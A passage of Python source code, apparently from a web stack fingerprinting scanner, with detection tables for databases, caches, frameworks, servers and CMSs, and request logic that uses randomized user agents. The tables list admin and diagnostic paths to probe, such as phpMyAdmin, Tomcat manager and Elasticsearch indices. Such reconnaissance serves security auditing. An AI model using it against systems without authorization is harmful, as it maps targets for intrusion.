                    'headers': ['x-mysql-proxy'],
                    'body_patterns': ['mysql proxy', 'proxysql'],
                    'behavioral_paths': []
                },
                'redis_sentinel': {
                    'headers': ['x-redis-sentinel'],
                    'body_patterns': ['redis sentinel', 'sentinel mode'],
                    'behavioral_paths': []
                },
                'mongodb_proxy': {
                    'headers': ['x-mongodb-proxy'],
                    'body_patterns': ['mongodb proxy', 'mongos'],
                    'behavioral_paths': []
                },
                'proxysql': {
                    'headers': [],
                    'body_patterns': ['proxysql', 'mysql load balancer'],
                    'behavioral_paths': []
                }
            },

            # Database inference: DB non è mai esposto direttamente via HTTP.
            # La detection è inferenziale: errori nel body, header proxy-DB,
            # correlazione con backend rilevato, path admin (phpmyadmin ecc.)
            #
            # Campi per ogni fingerprint:
            #   proxy_headers      – header HTTP specifici del DB/proxy (segnale forte)
            #   error_patterns     – regex negli error body 500 (segnale forte)
            #   body_patterns      – pattern in qualsiasi body (segnale medio)
            #   stack_trace_patterns – nomi di libreria in stack trace (segnale medio)
            #   tech_headers       – dict {header_name: substring_to_match}
            #                        es. {'X-Powered-By': 'php'} → MySQL probabile
            #                        empty string value = solo presenza dell'header
            #   cookie_patterns    – cookie name substrings che indicano il backend
            #   backend_correlation – linguaggi rilevati che correlano con questo DB
            #   behavioral_paths   – path admin/diagnostici da sondare (segnale debole)
            'database_detection': {
                'mysql_mariadb': {
                    'proxy_headers': ['x-mysql-proxy'],
                    'error_patterns': [
                        'you have an error in your sql syntax',
                        'mysql_fetch_array', 'mysql_num_rows',
                        'call to undefined function mysql',
                        'supplied argument is not a valid mysql result',
                        'com.mysql.jdbc', 'pdo::prepare', 'pdoexception',
                        'access denied for user.*@.*mysql',
                        'table.*doesn.*exist', 'unknown column.*in.*field list',
                        'mysql server has gone away',
                        'lost connection to mysql server',
                        'incorrect integer value',
                        'data too long for column',
                    ],
                    'body_patterns': [],
                    'stack_trace_patterns': [
                        'mysqli_', 'pdo\\\\mysql', 'doctrine\\\\dbal',
                        'illuminate\\\\database', 'laravel.*database',
                        'propel', 'zend_db',
                    ],
                    'tech_headers': {'X-Powered-By': 'php'},
                    'cookie_patterns': ['PHPSESSID', 'phpsessid'],
                    'backend_correlation': ['php', 'ruby', 'perl', 'python'],
                    'behavioral_paths': ['/phpmyadmin', '/pma', '/adminer',
                                         '/mysql', '/db', '/database'],
                },
                'postgresql': {
                    'proxy_headers': ['x-pgbouncer'],
                    'error_patterns': [
                        'pg_query', 'pg_execute', 'pgerror',
                        'activerecord::statementinvalid',
                        'org.postgresql.util.psqlexception',
                        'unterminated quoted string at or near',
                        'pg_hba.conf entry for host',
                        'fatal: password authentication failed for user',
                        'dbal\\\\driver\\\\pdopgsqlexception',
                        'relation.*does not exist',
                        'column.*does not exist',
                        'operator does not exist',
                        'syntax error at or near',
                        'invalid input syntax for type',
                    ],
                    'body_patterns': [],
                    'stack_trace_patterns': [
                        'activerecord', 'psycopg2', 'asyncpg',
                        'pg.pool', 'node-postgres', 'sequelize.*postgres',
                        'knex.*pg', 'sqlalchemy.*postgresql',
                    ],
                    'tech_headers': {
                        'X-Runtime': '',         # Ruby/Rails → PostgreSQL
                        'X-Powered-By': 'ruby',
                    },
                    'cookie_patterns': ['_session', '__Host-'],
                    'backend_correlation': ['ruby', 'python', 'java', 'golang', 'nodejs'],
                    'behavioral_paths': [],
                },
                'mssql': {
                    # Microsoft SQL Server — stack Windows/ASP.NET/dotnet
                    'proxy_headers': [],
                    'error_patterns': [
                        'microsoft ole db provider for sql server',
                        'unclosed quotation mark after the character string',
                        'incorrect syntax near',
                        'microsoft sql native client',
                        'sqlexception.*sql server',
                        'odbc sql server driver',
                        'mssqlexception', 'sqlserver.*error',
                        'server error in.*application',
                        'conversion failed when converting',
                        'invalid column name',
                        'object name.*is invalid',
                    ],
                    'body_patterns': [],
                    'stack_trace_patterns': [
                        'system.data.sqlclient', 'microsoft.data.sqlclient',
                        'entityframework', 'dapper', 'sqlconnection',
                        'system.data.entity',
                    ],
                    'tech_headers': {
                        'X-AspNet-Version': '',    # .NET → MSSQL
                        'X-AspNetMvc-Version': '',
                        'X-Powered-By': 'asp.net',
                    },
                    'cookie_patterns': ['ASP.NET_SessionId', 'ASPSESSIONid',
                                        '.ASPXAUTH', '.AspNet.'],
                    'backend_correlation': ['dotnet', 'asp.net', 'java'],
                    'behavioral_paths': [],
                },
                'sqlite': {
                    # SQLite — tipico in app piccole, dev, Django/Flask senza config DB
                    'proxy_headers': [],
                    'error_patterns': [
                        'sqlite3.operationalerror',
                        'sqlite3.integrityerror',
                        'sqlite3.databaseerror',
                        'unable to open database file',
                        'disk i/o error',
                        'database disk image is malformed',
                        'no such table',
                        'no such column',
                        'sqlite error',
                    ],
                    'body_patterns': [],
                    'stack_trace_patterns': [
                        'sqlite3', 'better-sqlite3', 'sqlalchemy.*sqlite',
                        'django.*sqlite', 'sequelize.*sqlite',
                    ],
                    'tech_headers': {},
                    'cookie_patterns': ['sessionid', 'django_session'],
                    'backend_correlation': ['python', 'php', 'ruby', 'nodejs'],
                    'behavioral_paths': [],
                },
                'mongodb': {
                    'proxy_headers': ['x-mongodb-proxy'],
                    'error_patterns': [
                        'mongoerror', 'bsontypeerror', 'mongoclient',
                        'mongoexception', 'e11000 duplicate key error',
                        'failed to connect to.*27017', 'mongod',
                        'mongowriteconcernerror',
                        'mongonetworkerror',
                        'queryfailed.*mongo',
                    ],
                    'body_patterns': ['"_id":', '"$oid":'],
                    'stack_trace_patterns': [
                        'mongoose', 'mongodb\\\\driver', 'pymongo',
                        'motor', 'mongoengine',
                    ],
                    'tech_headers': {},
                    'cookie_patterns': ['connect.sid'],  # Express/Node → spesso MongoDB
                    'backend_correlation': ['nodejs', 'python', 'ruby'],
                    'behavioral_paths': [],
                },
                'cassandra': {
                    # Cassandra — wide-column store, usato spesso con Java/Python
                    'proxy_headers': [],
                    'error_patterns': [
                        'cassandraexception', 'com.datastax.driver',
                        'com.datastax.oss', 'nohodeavailableexception',
                        'invalidquerymessage', 'unavailableexception',
                        'cassandra.policies', 'readtimeoutexception',
                        'writetimeoutexception',
                    ],
                    'body_patterns': [],
                    'stack_trace_patterns': [
                        'datastax', 'cassandra-driver', 'astra',
                        'com.datastax', 'cassandra.cluster',
                    ],
                    'tech_headers': {},
                    'cookie_patterns': [],
                    'backend_correlation': ['java', 'python', 'nodejs'],
                    'behavioral_paths': [],
                },
                'couchdb': {
                    # CouchDB — document store, API REST nativa su porta 5984
                    'proxy_headers': [],
                    'error_patterns': [
                        '"error".*"not_found"', '"error".*"bad_request"',
                        '"error".*"unauthorized"',
                        'org.apache.couchdb',
                        '"reason".*"missing"',
                    ],
                    'body_patterns': ['"_rev":', '"_id":', '"total_rows":', '"offset":'],
                    'stack_trace_patterns': [
                        'pouchdb', 'cradle', 'nano.*couch',
                        'cloudant', 'couchdb',
                    ],
                    'tech_headers': {},
                    'cookie_patterns': ['AuthSession'],  # CouchDB usa AuthSession cookie
                    'backend_correlation': ['nodejs', 'python', 'erlang'],
                    'behavioral_paths': ['/_utils/', '/_all_dbs', '/_active_tasks'],
                },
                # Redis è un cache layer, non un DB — già gestito in cache_layer_detection.
                # Non duplicato qui per evitare classificazione errata.
                'elasticsearch': {
                    'proxy_headers': ['x-elastic-product'],
                    'error_patterns': [
                        'indexnotfoundexception', 'index_not_found_exception',
                        'no alive nodes found in your cluster',
                        'elasticsearch.exceptions',
                        'org.elasticsearch',
                        'shardsfailedException',
                        'strictdynamicmappingexception',
                        'mapperparsingexception',
                    ],
                    'body_patterns': ['"_shards":', '"hits":', '"_index":',
                                      '"timed_out":', 'elasticsearch'],
                    'stack_trace_patterns': [
                        'elasticsearch-py', 'org.elasticsearch',
                        'spring-data-elasticsearch',
                    ],
                    'tech_headers': {'X-Elastic-Product': ''},
                    'cookie_patterns': [],
                    'backend_correlation': [],
                    'behavioral_paths': ['/_cat/health', '/_cluster/health',
                                          '/_cat/indices', '/_nodes'],
                },
                'opensearch': {
                    # OpenSearch — fork Elasticsearch (AWS); distingue per header
                    'proxy_headers': ['x-opensearch-product'],
                    'error_patterns': [
                        'opensearchexception', 'org.opensearch',
                        'indexnotfoundexception', 'no alive nodes found',
                        'opensearch.exceptions',
                    ],
                    'body_patterns': ['"_shards":', '"hits":', '"_index":', '"opensearch"'],
                    'stack_trace_patterns': [
                        'opensearch-py', 'org.opensearch',
                        'spring-data-opensearch',
                    ],
                    'tech_headers': {'X-OpenSearch-Product': ''},
                    'cookie_patterns': [],
                    'backend_correlation': [],
                    'behavioral_paths': ['/_cluster/health', '/_cat/health',
                                          '/_cat/indices'],
                },
                'neo4j': {
                    # Neo4j — graph database, API Bolt/HTTP su porta 7474/7687
                    'proxy_headers': [],
                    'error_patterns': [
                        'neo4j.exceptions', 'neoclienterror',
                        'org.neo4j', 'cypher syntax error',
                        'neo4j.v1', 'neo4j.exceptions.cypher',
                        'clienterror.statement.syntaxerror',
                    ],
                    'body_patterns': ['"neo4j"', '"nodes":', '"relationships":',
                                      '"columns":', '"data":'],
                    'stack_trace_patterns': [
                        'neo4j-driver', 'py2neo', 'neomodel',
                        'spring-data-neo4j', 'neo4j.GraphDatabase',
                    ],
                    'tech_headers': {},
                    'cookie_patterns': [],
                    'backend_correlation': ['java', 'python', 'nodejs'],
                    'behavioral_paths': ['/browser/', '/db/neo4j/tx'],
                },
                'influxdb': {
                    # InfluxDB — time series database, API HTTP nativa
                    'proxy_headers': ['x-influxdb-version', 'x-influxdb-build'],
                    'error_patterns': [
                        'influxdb', 'influxerror', 'influxql',
                        'error parsing query', 'field type conflict',
                        'retention policy not found',
                    ],
                    'body_patterns': ['"results":', '"series":', '"statement_id":'],
                    'stack_trace_patterns': [
                        'influxdb-client', 'influxdb3-python',
                        'com.influxdb', 'influxdb_client',
                    ],
                    'tech_headers': {'X-Influxdb-Version': '', 'X-Influxdb-Build': ''},
                    'cookie_patterns': [],
                    'backend_correlation': ['python', 'golang', 'nodejs'],
                    'behavioral_paths': ['/ping', '/health', '/api/v2/health'],
                },
                'solr': {
                    # Apache Solr — search engine, API HTTP su porta 8983
                    'proxy_headers': [],
                    'error_patterns': [
                        'org.apache.solr', 'solrexception',
                        'remote solr server returned', 'solrquery',
                        'parseerror.*solr', 'solr.common',
                    ],
                    'body_patterns': ['"responseheader":', '"qtime":', '"numfound":',
                                      '"solr"'],
                    'stack_trace_patterns': [
                        'solrj', 'pysolr', 'sunspot', 'acts_as_solr',
                        'org.apache.solr',
                    ],
                    'tech_headers': {},
                    'cookie_patterns': [],
                    'backend_correlation': ['java', 'ruby', 'python'],
                    'behavioral_paths': ['/solr/admin/', '/solr/#/'],
                },
                'clickhouse': {
                    # ClickHouse — OLAP columnar DB, API HTTP su porta 8123
                    'proxy_headers': ['x-clickhouse-server-display-name',
                                      'x-clickhouse-query-id'],
                    'error_patterns': [
                        'db::exception', 'clickhouse exception',
                        'code:.*db::exception', 'unknown table',
                        'there is no query to execute',
                        'clickhouse.driver',
                    ],
                    'body_patterns': ['"meta":', '"data":', '"rows":', '"statistics":'],
                    'stack_trace_patterns': [
                        'clickhouse-driver', 'clickhouse-connect',
                        'asynch', 'com.clickhouse',
                    ],
                    'tech_headers': {'X-ClickHouse-Server-Display-Name': '', 'X-ClickHouse-Query-Id': ''},
                    'cookie_patterns': [],
                    'backend_correlation': ['python', 'golang', 'java'],
                    'behavioral_paths': ['/?query=SELECT+1', '/play'],
                },
                'oracle': {
                    'proxy_headers': [],
                    'error_patterns': [
                        'ora-00001', 'ora-00907', 'ora-01017', 'ora-12541',
                        'oracle.jdbc', 'java.sql.sqlrecoverableexception',
                        'oracle error', 'cx_oracle',
                        'ora-00933', 'ora-00942', 'ora-01722',
                        'oracle.*violation of unique constraint',
                    ],
                    'body_patterns': [],
                    'stack_trace_patterns': [
                        'oracle.jdbc', 'cx_oracle', 'oracle.ucp',
                        'orawrap', 'spring.*oracle', 'hibernate.*oracle',
                    ],
                    'tech_headers': {},
                    'cookie_patterns': [],
                    'backend_correlation': ['java', 'php', 'python'],
                    'behavioral_paths': [],
                },
            },

            'cache_layer_detection': {
                'redis': {
                    'headers': ['x-redis-cache', 'x-cache-redis'],
                    'body_patterns': ['redis', 'redis cache'],
                    'behavioral_paths': []
                },
                'memcached': {
                    'headers': ['x-memcached', 'x-cache-memcached'],
                    'body_patterns': ['memcached'],
                    'behavioral_paths': []
                },
                'varnish_cache': {
                    'headers': ['x-varnish', 'x-cache'],
                    'body_patterns': ['varnish'],
                    'behavioral_paths': []
                },
                'cloudflare_cache': {
                    'headers': ['cf-cache-status', 'cf-ray'],
                    'body_patterns': ['cloudflare cache'],
                    'behavioral_paths': []
                },
                'fastly_cache': {
                    'headers': ['x-cache', 'x-cache-hits', 'fastly-debug-digest'],
                    'body_patterns': ['fastly cache'],
                    'behavioral_paths': []
                },
                'nginx_cache': {
                    'headers': ['x-cache-status', 'x-nginx-cache'],
                    'body_patterns': ['nginx cache'],
                    'behavioral_paths': []
                }
            },

            'microservice_detection': {
                'spring_boot': {
                    'headers': ['x-application-context'],
                    'body_patterns': ['spring boot', 'whitelabel error page'],
                    'behavioral_paths': ['/actuator/health', '/actuator/info']
                },
                'nodejs_express': {
                    # Issue #82: the previous 'x-powered-by' bare-name entry
                    # matched the header NAME in the haystack and fired on every
                    # target. Value-contextual match now, so only an actual
                    # Express server (`X-Powered-By: Express`) triggers +40.
                    'headers': [r'x-powered-by:\s*express'],
                    # The bare word 'express' was defeated by any copy that
                    # contains the English word ("express delivery", "American
                    # Express", etc.). Require Express-specific markers.
                    'body_patterns': [
                        'powered by express',
                        'cannot get /',    # the classic 404 served by Express
                        'expressjs',
                    ],
                    'behavioral_paths': []
                },
                'django': {
                    'headers': [],  # x-frame-options is too generic (used by many frameworks)
                    'body_patterns': ['django', 'csrfmiddlewaretoken', 'django-debug-toolbar'],
                    'behavioral_paths': ['/admin', '/django-admin', '/__debug__']
                },
                'flask': {
                    'headers': ['server:.*werkzeug', 'server:.*python'],
                    'body_patterns': ['werkzeug', 'flask'],
                    'behavioral_paths': []
                },
                'aspnet_core': {
                    'headers': ['x-aspnet-version', 'x-aspnetmvc-version'],
                    'body_patterns': ['asp.net', 'microsoft.aspnetcore'],
                    'behavioral_paths': []
                },
                'fastapi': {
                    'headers': ['server:.*uvicorn', 'server:.*starlette'],
                    'body_patterns': ['fastapi', 'swagger', 'openapi'],
                    'behavioral_paths': ['/docs', '/openapi.json']
                },
                'gin': {
                    'headers': [],
                    'body_patterns': ['gin web framework', 'gin-gonic'],
                    'behavioral_paths': []
                },
                'rails': {
                    'headers': ['x-runtime', 'x-request-id'],
                    'body_patterns': ['ruby on rails', 'action controller'],
                    'behavioral_paths': []
                }
            },

            'backend_detection': {
                # Web Servers
                'nginx': {
                    'server_patterns': ['nginx'],
                    'tech_headers': {'Server': 'nginx'},
                    'framework_patterns': ['nginx'],
                    'behavioral_paths': ['/nginx_status'],
                    'error_patterns': ['nginx error', '502 bad gateway']
                },
                'apache': {
                    'server_patterns': ['apache'],
                    'tech_headers': {'Server': 'apache'},
                    'framework_patterns': ['apache'],
                    'behavioral_paths': [],
                    'error_patterns': ['apache', 'server at', 'port']
                },
                'iis': {
                    'server_patterns': ['microsoft-iis', 'iis'],
                    'tech_headers': {'Server': 'microsoft-iis', 'X-Powered-By': 'asp.net'},
                    'framework_patterns': ['iis', 'asp.net'],
                    'behavioral_paths': [],
                    'error_patterns': ['server error in', 'runtime error']
                },
                'lighttpd': {
                    'server_patterns': ['lighttpd'],
                    'tech_headers': {'Server': 'lighttpd'},
                    'framework_patterns': ['lighttpd'],
                    'behavioral_paths': [],
                    'error_patterns': []
                },
                'caddy': {
                    'server_patterns': ['caddy'],
                    'tech_headers': {'Server': 'caddy'},
                    'framework_patterns': ['caddy'],
                    'behavioral_paths': [],
                    'error_patterns': []
                },
                'openresty': {
                    'server_patterns': ['openresty'],
                    'tech_headers': {'Server': 'openresty'},
                    'framework_patterns': ['openresty', 'lua'],
                    'behavioral_paths': [],
                    'error_patterns': []
                },
                # Application Servers
                'tomcat': {
                    'server_patterns': ['tomcat'],
                    'tech_headers': {'Server': 'apache-coyote', 'X-Powered-By': 'servlet'},
                    'framework_patterns': ['tomcat', 'apache tomcat'],
                    'behavioral_paths': ['/manager/html'],
                    'error_patterns': ['apache tomcat', 'http status']
                },
                'jetty': {
                    'server_patterns': ['jetty'],
                    'tech_headers': {'Server': 'jetty'},
                    'framework_patterns': ['jetty'],
                    'behavioral_paths': [],
                    'error_patterns': ['powered by jetty']
                },
                'undertow': {
                    'server_patterns': ['undertow'],
                    'tech_headers': {'Server': 'undertow'},
                    'framework_patterns': ['undertow'],
                    'behavioral_paths': [],
                    'error_patterns': []
                },
                'gunicorn': {
                    'server_patterns': ['gunicorn'],
                    'tech_headers': {'Server': 'gunicorn'},
                    'framework_patterns': ['gunicorn'],
                    'behavioral_paths': [],
                    'error_patterns': []
                },
                'uwsgi': {
                    'server_patterns': ['uwsgi'],
                    'tech_headers': {'Server': 'uwsgi'},
                    'framework_patterns': ['uwsgi'],
                    'behavioral_paths': [],
                    'error_patterns': []
                },
                'puma': {
                    'server_patterns': ['puma'],
                    'tech_headers': {'Server': 'puma'},
                    'framework_patterns': ['puma'],
                    'behavioral_paths': [],
                    'error_patterns': []
                },
                # Runtime/Language Detection
                'php': {
                    'server_patterns': [],
                    'tech_headers': {'X-Powered-By': 'php'},
                    'framework_patterns': ['php'],
                    'behavioral_paths': [],
                    'error_patterns': ['fatal error', 'parse error', 'warning:', 'in /var/www']
                },
                'nodejs': {
                    'server_patterns': [],
                    'tech_headers': {'X-Powered-By': 'express'},
                    'framework_patterns': ['node.js', 'express'],
                    'behavioral_paths': [],
                    'error_patterns': ['cannot get', 'typeerror', 'referenceerror']
                },
                'python': {
                    'server_patterns': [],
                    'tech_headers': {},
                    'framework_patterns': ['django', 'flask', 'fastapi', 'werkzeug'],
                    'behavioral_paths': [],
                    'error_patterns': ['traceback', 'python', 'wsgi']
                },
                'ruby': {
                    'server_patterns': [],
                    'tech_headers': {'X-Runtime': ''},
                    'framework_patterns': ['ruby', 'rails'],
                    'behavioral_paths': [],
                    'error_patterns': ['ruby', 'activerecord']
                },
                'golang': {
                    'server_patterns': [],
                    'tech_headers': {},
                    'framework_patterns': ['gin', 'echo', 'fiber'],
                    'behavioral_paths': [],
                    'error_patterns': ['go runtime', 'panic']
                }
            },

            'cms_detection': {
                'wordpress': {
                    'headers': ['x-pingback'],
                    'cookies': ['wordpress_', 'wp-settings-', 'wordpress_logged_in', 'wp_lang'],
                    'body_patterns': [
                        'wp-content/', 'wp-includes/', '/wp-json/', 'xmlrpc.php',
                        'wp-embed.min.js', 'wp-emoji-release.min.js'
                    ],
                    'behavioral_paths': ['/wp-login.php', '/wp-admin/', '/wp-json/wp/v2/'],
                    'tech_headers': {'x-pingback': 'xmlrpc.php'},
                },
                'drupal': {
                    'headers': ['x-drupal-cache', 'x-drupal-dynamic-cache', 'x-generator'],
                    'cookies': ['SESS', 'SSESS', 'Drupal.visitor.'],
                    'body_patterns': [
                        'sites/default/files', 'drupal.js', 'Drupal.settings',
                        '/sites/all/', 'drupal/misc/'
                    ],
                    'behavioral_paths': ['/user/login', '/node', '/?q=user/login'],
                    'tech_headers': {'x-generator': 'Drupal'},
                },
                'joomla': {
                    'headers': [],
                    'cookies': ['joomla_user_state', 'joomla_session'],
                    'body_patterns': [
                        '/media/jui/', '/components/com_', '/templates/system/',
                        'mootools-core', 'joomla!'
                    ],
                    'behavioral_paths': ['/administrator/', '/administrator/index.php'],
                    'tech_headers': {},
                },
                'typo3': {
                    'headers': [],
                    'cookies': ['fe_typo_user', 'be_typo_user'],
                    'body_patterns': [
                        'typo3temp', '/typo3conf/', 'typo3/sysext', 'TYPO3'
                    ],
                    'behavioral_paths': ['/typo3/', '/typo3/backend.php'],
                    'tech_headers': {},
                },
                'magento': {
                    'headers': ['x-magento-cache-control', 'x-magento-vary',
                                'x-magento-cache-debug'],
                    # Magento 1 (frontend/adminhtml) + Magento 2 (mage-cache-*,
                    # form_key). Many prod M2 sites are behind a CDN that
                    # strips Set-Cookie, so cookies alone are rarely enough —
                    # body_patterns below carry the detection.
                    'cookies': ['frontend', 'adminhtml', 'PHPSESSID',
                                'mage-cache-storage', 'mage-cache-sessid',
                                'form_key', 'X-Magento-Vary'],
                    # Magento 1 patterns (mage/, /skin/frontend/) PLUS the
                    # Magento 2 Luma/blank-theme markers that survive CDN
                    # caching: pub/static asset paths, requirejs-config, and
                    # the Luma body classes / data-mage-init attributes.
                    'body_patterns': [
                        'mage/', 'Mage.Cookies', '/skin/frontend/', 'js/mage/',
                        'Magento_Ui', 'data-mage-init',
                        # Magento 2 (added to catch vidaxl-style M2 deploys):
                        '/pub/static/', '/static/version', 'mage-cache-storage',
                        'requirejs-config.js', 'Magento_Theme',
                        'page-wrapper', 'checkout/cart/',
                    ],
                    'behavioral_paths': ['/admin', '/downloader/',
                                         '/customer/account/login',
                                         '/checkout/cart'],
                    'tech_headers': {'x-magento-cache-debug': ''},
                },
                'shopify': {
                    'headers': ['x-shopify-stage', 'x-shopify-request-id', 'x-shopid', 'x-shardid'],
                    'cookies': ['_shopify_', '_session_id', 'cart'],
                    'body_patterns': [
                        'Shopify.', '/cdn.shopify.com/', 'myshopify.com',
                        'shopify_pay', 'window.Shopify'
                    ],
                    'behavioral_paths': ['/admin', '/checkout', '/cart'],
                    'tech_headers': {},
                },
                'prestashop': {
                    'headers': [],
                    'cookies': ['PrestaShop-', 'id_cart', 'id_currency', 'id_lang'],
                    'body_patterns': [
                        'prestashop', '/modules/blockcart/', 'var prestashop',
                        'PrestaShop', 'id_product'
                    ],
                    'behavioral_paths': ['/admin', '/index.php?controller=authentication'],
                    'tech_headers': {},
                },
                'woocommerce': {
                    'headers': [],
                    'cookies': ['woocommerce_', 'wc_cart_hash_', 'woocommerce_items_in_cart'],
                    'body_patterns': [
                        'woocommerce', 'WooCommerce', '/wc-api/', 'wc_add_to_cart_nonce',
                        'data-product_id', 'wc-checkout'
                    ],
                    'behavioral_paths': ['/shop', '/cart', '/my-account'],
                    'tech_headers': {},
                },
                'ghost': {
                    'headers': ['x-ghost-cache-status'],
                    'cookies': ['ghost-admin-api-session'],
                    'body_patterns': [
                        'ghost-url', 'ghost.io', 'content/themes/casper',
                        'window.ghost', '/@tryghost/'
                    ],
                    'behavioral_paths': ['/ghost/', '/ghost/api/'],
                    'tech_headers': {'x-ghost-cache-status': ''},
                },
                'strapi': {
                    'headers': [],
                    'cookies': [],
                    'body_patterns': ['strapi', '"strapiVersion"', '/uploads/'],
                    'behavioral_paths': ['/admin', '/admin/auth/login', '/_health'],
                    'tech_headers': {},
                },
                'umbraco': {
                    'headers': [],
                    'cookies': ['UMB_UCONTEXT', 'UMB-XSRF-TOKEN'],
                    'body_patterns': ['umbracoNaviHide', 'UmbracoContext', '/umbraco/'],
                    'behavioral_paths': ['/umbraco/', '/umbraco/backoffice/'],
                    'tech_headers': {},
                },
                'craft_cms': {
                    'headers': [],  # x-powered-by alone is too generic; value must match
                    'cookies': ['CraftSessionId', 'CRAFT_CSRF_TOKEN'],
                    'body_patterns': ['craft.app', 'craftcms', 'Craft CMS'],
                    'behavioral_paths': ['/admin', '/index.php?p=admin'],
                    'tech_headers': {'x-powered-by': 'Craft CMS'},
                },
            },
        }

    def log(self, category: str, message: str, level: str = "INFO"):
        """Structured logging"""
        timestamp = time.strftime('%H:%M:%S')
        icons = {"INFO": "ℹ️", "SUCCESS": "✅", "WARNING": "⚠️", "ERROR": "❌", "DISCOVERY": "🔍"}
        print(f"[{timestamp}] {icons.get(level, '•')} [{category}] {message}")

    def get_compiled_regex(self, pattern: str, flags: int = re.IGNORECASE):
        """Get compiled regex from cache or compile and cache it"""
        cache_key = (pattern, flags)
        if cache_key not in self.regex_cache:
            self.regex_cache[cache_key] = re.compile(pattern, flags)
        return self.regex_cache[cache_key]

    def send_baseline_request(self) -> requests.Response:
        """Send initial request to analyze raw stack response"""
        headers = {
            'User-Agent': get_random_user_agent(),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'DNT': '1',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        }

        # Apply rate limiting with jitter
        self.rate_limiter.wait()

        response = self.session.get(self.target_url, headers=headers, timeout=15)

        # Auto-detect protocols
        self.detect_protocols(response)

        return response

    def detect_protocols(self, response: requests.Response):
        """
        Auto-detect HTTP version and protocol capabilities.
        Updates self.stack with protocol information.
        """
        protocols = {
            'http1': False,
            'http2': False,
            'http3': False,
            'websocket': False,
            'grpc': False
        }

        # Check HTTP/2 via raw response
        if hasattr(response, 'raw') and hasattr(response.raw, 'version'):
            if response.raw.version == 20:  # HTTP/2 version code
                protocols['http2'] = True
                self.log("PROTOCOL", "Detected HTTP/2", "SUCCESS")

        # Check via Server header
        server = response.headers.get('Server', '').lower()
        if 'http/2' in server or 'h2' in server:
            protocols['http2'] = True
            self.log("PROTOCOL", "Detected HTTP/2 via Server header", "SUCCESS")

        # Check HTTP/3 via Alt-Svc header
        alt_svc = response.headers.get('Alt-Svc', '').lower()
        if 'h3=' in alt_svc or 'h3-' in alt_svc:
            protocols['http3'] = True
            self.log("PROTOCOL", f"Detected HTTP/3 via Alt-Svc: {alt_svc}", "SUCCESS")

        # Check WebSocket support
        upgrade = response.headers.get('Upgrade', '').lower()
        if 'websocket' in upgrade:
            protocols['websocket'] = True
            self.log("PROTOCOL", "WebSocket upgrade available", "INFO")

        # Check gRPC
        content_type = response.headers.get('Content-Type', '').lower()
        if 'application/grpc' in content_type:
            protocols['grpc'] = True
            self.log("PROTOCOL", "Detected gRPC", "SUCCESS")

        # Default to HTTP/1.x if nothing else detected
        if not protocols['http2'] and not protocols['http3']:
            protocols['http1'] = True
            self.log("PROTOCOL", "Using HTTP/1.x", "INFO")

        # Store in stack
        self.stack['protocols'] = protocols

        return protocols

    # Headers that are too generic to identify a specific vendor by their mere
    # presence (their VALUE may still identify something, handled elsewhere).
    # A fingerprint must NOT be matched on one of these alone (finding F1).
    _GENERIC_HEADERS = frozenset({
        'x-powered-by', 'x-request-id', 'x-correlation-id', 'x-runtime',
        'x-response-time', 'x-forwarded-for', 'x-forwarded-host',
        'x-forwarded-proto', 'forwarded', 'server', 'via',
        'date', 'content-type', 'content-length', 'connection', 'vary',
        'etag', 'age', 'cache-control', 'accept-ranges', 'x-frame-options',
        # generic caching headers emitted by many CDNs/proxies — presence alone
        # must not attribute a specific vendor (handled by the discovery map).
        'x-cache', 'x-cache-hits', 'x-cache-status', 'x-served-by',
    })

    def analyze_header_timeline(self, response: requests.Response) -> List[Dict]:
        """
        Enhanced header timeline analysis to reconstruct processing chain.
        Uses comprehensive fingerprinting and multi-step discovery for better accuracy.
        """
        timeline = []
        headers = response.headers
        discovered_components = set()

        # 1. Detection via Fingerprints (The most reliable source)
        for category, providers in self.fingerprints.items():
            for provider_name, patterns in providers.items():
                match_found = False
                
                # Check headers — EXACT header-name match (not substring), and a
                # generic header may not identify a vendor by presence alone (F1).
                if 'headers' in patterns and isinstance(patterns['headers'], list):
                    present = {h.lower() for h in headers}
                    for h_pattern in patterns['headers']:
                        hp = h_pattern.lower()
                        if hp in self._GENERIC_HEADERS:
                            continue
                        if hp in present:
                            match_found = True
                            break
                elif 'headers' in patterns and isinstance(patterns['headers'], dict):
                    for h_name, expected_val in patterns['headers'].items():
                        if h_name.lower() in self._GENERIC_HEADERS:
                            continue
                        if h_name in headers and expected_val.lower() in headers[h_name].lower():
                            match_found = True
                            break

                # Check cookies
                if not match_found and 'cookies' in patterns:
                    for c_pattern in patterns['cookies']:
                        for cookie_name in response.cookies.keys():
                            if c_pattern.lower() in cookie_name.lower():
                                match_found = True
                                break
                        if match_found: break

                # Check tech_headers {header_name: value-substring} — a generic
                # header (e.g. X-Powered-By) must not attribute a specific vendor (F1).
                if not match_found and 'tech_headers' in patterns:
                    for h_name, expected_val in patterns['tech_headers'].items():
                        if h_name.lower() in self._GENERIC_HEADERS:
                            continue
                        if h_name in headers and expected_val.lower() in headers[h_name].lower():
                            match_found = True
                            break

                if match_found and provider_name not in discovered_components:
                    discovered_components.add(provider_name)
                    timeline.append({
                        'order': self._get_layer_order(category),
                        'type': self._CATEGORY_TO_TYPE.get(category, category.split('_')[0]),
                        'name': provider_name,
                        'evidence': f"Matched fingerprint: {provider_name}",
                        'component': provider_name
                    })

        # 2. Detailed Via Header Analysis (Chain Discovery)
        via_header = headers.get('Via', '')
        if via_header:
            hops = [h.strip() for h in via_header.split(',')]
            for idx, hop in enumerate(hops):
                comp = self._identify_from_via(hop)
                timeline.append({
                    'order': 50 + idx, # Proxies are middle-ground
                    'type': 'proxy',
                    'raw': hop,
                    'component': comp,
                    'name': comp
                })

        # 3. Forwarding Analysis
        for h_name in ['X-Forwarded-For', 'X-Forwarded-Host', 'X-Forwarded-Proto', 'Forwarded']:
            if h_name in headers:
                timeline.append({
                    'order': 40,
                    'type': 'forwarding',
                    'raw': f"{h_name}: {headers[h_name]}",
                    'component': 'forwarding_layer',
                    'name': h_name.lower()
                })

        # 4. Infrastructure & Discovery Headers
        # 'component' is the vendor/role identified by the header NAME. Only
        # value-identifying headers (Server, X-Powered-By, X-Backend-Server) have
        # component=None and derive the component from the value — for the others
        # the value is an id/status/timing and must NOT become the component (F7).
        discovery_map = {
            'X-Served-By': {'type': 'infrastructure', 'order': 30, 'component': 'fastly'},
            'X-Backend-Server': {'type': 'infrastructure', 'order': 80, 'component': None},
